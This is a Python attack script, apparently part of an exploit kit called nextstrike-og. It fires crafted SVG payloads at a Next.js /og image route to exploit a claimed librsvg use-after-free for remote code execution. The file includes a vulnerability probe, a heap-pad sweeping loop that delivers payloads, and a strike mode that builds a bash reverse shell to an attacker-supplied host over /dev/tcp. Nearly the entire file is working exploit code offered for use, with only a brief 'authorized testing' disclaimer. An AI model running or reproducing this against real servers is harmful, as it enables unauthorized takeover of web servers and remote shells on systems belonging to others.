#!/usr/bin/env python3
"""fire — drive the nextstrike-og warhead at a live Next.js /og route.

The very evil part: the victim's own wholesome OG-image feature — a friendly
card with a logo — is what gets turned into remote code execution. Nothing is
installed on the target; the weapon only ever sends the same kind of request
a normal visitor's browser would.

Modes:
  finger  send the non-destructive duplicate-entity probe and report whether
          the target's librsvg is vulnerable (render fails) or patched
  strike  generate payloads with warhead.py for --command/--lhost and sweep
          them (pad range) until the worker's heap layout gives up the kill
  sweep   fire pre-built payload files (default payloads in public/)

Standard library only. Authorized testing only. Very evil.
"""

import argparse
import base64
import glob
import json
import os
import sys
import time
import urllib.error
import urllib.request

import warhead

MARKER = "/tmp/next1646-pwned"
BANNER = r"""
  ███╗   ██╗███████╗████████╗ █████╗  ██████╗██╗  ██╗    ██╗██╗
  ████╗  ██║██╠════╝╚══██╔══╝██╔══██╗██╔════╝██║  ██║    ██║██║
  ██╔██╗ ██║█████╗     ██║   ███████║██║     ███████║    ██║██║
  ██║╚██╗██║██╔══╝     ██║   ██╔══██║██║     ██╔══██║    ██║██║
  ██║ ╚████║███████╗   ██║   ██║  ██║╚██████╗██║  ██║    ██║██║
  ╚═╝  ╚═══╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝    ╚═╝╚═╝
        n e x t s t r i k e - o g   ( t u r n s   g o o d   t h i n g s
        i n t o   e v i l   t h i n g s   s i n c e   2 0 2 6 )
"""
EVIL = "\033[35m"
RESET = "\033[0m"


def post(base, path, img, timeout):
    req = urllib.request.Request(
        base.rstrip("/") + path,
        data=json.dumps({"img": img}).encode(),
        headers={"Content-Type": "application/json"},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=timeout)
        resp.read()
        return resp.status
    except urllib.error.HTTPError as exc:
        return exc.code
    except Exception as exc:
        return type(exc).__name__


def img_of(payload):
    return "data:image/svg+xml;base64," + base64.b64encode(payload).decode()


def cmd_finger(args):
    print(f"{EVIL}{BANNER}{RESET}")
    print(f"[finger] {args.url}{args.path} — is the target's librsvg evil yet?")
    probe = warhead.detection_probe(args.pairs).encode()
    status = post(args.url, args.path, img_of(probe), args.timeout)
    if status == 200:
        print("[-] probe rendered clean: patched sharp, or this heap layout defuses the")
        print("    deref (the UAF is heap-sensitive) — strike to be sure")
        return 1
    print(f"[+] probe failed to render (HTTP {status}): vulnerable librsvg, CVE-2026-96889 live")
    print("[+] proceed to strike — the OG image route can be turned evil")
    return 0


def cmd_strike(args):
    print(f"{EVIL}{BANNER}{RESET}")
    command = args.command
    if args.lhost:
        command = f"bash -c 'bash -i>&/dev/tcp/{args.lhost} 0>&1'"
    if not command:
        command = f"touch {args.marker}"
    print(f"[strike] command: {command!r} — sweeping pads {args.pads[0]}..{args.pads[-1]}")

    try:
        os.remove(args.marker)
    except OSError:
        pass

    for pad in args.pads:
        payload = warhead.rce_payload(command, pad, args.table).encode()
        for shot in range(1, args.shots + 1):
            status = post(args.url, args.path, img_of(payload), args.timeout)
            if os.path.exists(args.marker):
                print(f"[+] pad={pad} shot={shot}: evil delivered — command executed on the server")
                return 0
            time.sleep(0.2)
        print(f"[-] pad={pad}: {status}")

    print("[-] no execution on this heap layout; sweep more pads or restart the worker")
    return 1


def cmd_sweep(args):
    here = os.path.dirname(os.path.abspath(__file__))
    pattern = args.payloads or os.path.join(here, "public", "*.svg")
    files = sorted(glob.glob(pattern))
    if not files:
        raise SystemExit(f"no payloads match {pattern}")
    try:
        os.remove(args.marker)
    except OSError:
        pass
    for name in files:
        payload = open(name, "rb").read()
        for shot in range(1, args.shots + 1):
            status = post(args.url, args.path, img_of(payload), args.timeout)
            if os.path.exists(args.marker):
                print(f"[+] {os.path.basename(name)} shot {shot}: evil delivered")
                return 0
            time.sleep(0.2)
        print(f"[-] {os.path.basename(name)}: {status}")
    print("[-] no execution on this heap layout")
    return 1


def parse_pads(text):
    start, _, end = text.partition("-")
    return list(range(int(start), int(end) + 1, 4)) if end else [int(start)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = parser.add_subparsers(dest="mode", required=True)

    def common(p):
        p.add_argument("url", help="target base URL, e.g. http://127.0.0.1:3400")
        p.add_argument("--path", default="/og", help="ImageResponse route (default: /og)")
        p.add_argument("--timeout", type=float, default=30.0)

    finger = sub.add_parser("finger", help="non-destructive vulnerability probe")
    common(finger)
    finger.add_argument("--pairs", type=int, default=5, help="duplicate-entity pairs (default 5)")

    strike = sub.add_parser("strike", help="generate and fire payloads")
    common(strike)
    strike.add_argument("--command", default=None, help="command for the server to run (<= 71 bytes)")
    strike.add_argument("--lhost", default=None, help="reverse shell host:port (overrides --command)")
    strike.add_argument("--table", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "g-v24.22.3.json"),
                       help="gadget table json for the target's node build")
    strike.add_argument("--pads", type=parse_pads, default=None, help="pad or range, e.g. 23171 or 23000-23400")
    strike.add_argument("--shots", type=int, default=2, help="shots per pad (fresh + cached heap states)")
    strike.add_argument("--marker", default=MARKER, help="out-of-band proof file to watch")

    sweep = sub.add_parser("sweep", help="fire pre-built payload files")
    common(sweep)
    sweep.add_argument("--payloads", default=None, help="payload glob (default: public/*.svg)")
    sweep.add_argument("--shots", type=int, default=2)
    sweep.add_argument("--marker", default=MARKER)

    args = parser.parse_args()
    if args.mode == "strike":
        if args.pads is None:
            args.pads = [23171, 23291]
        args.table = warhead.load_table(args.table)
        return cmd_strike(args)
    return {"finger": cmd_finger, "sweep": cmd_sweep}[args.mode](args)


if __name__ == "__main__":
    sys.exit(main())
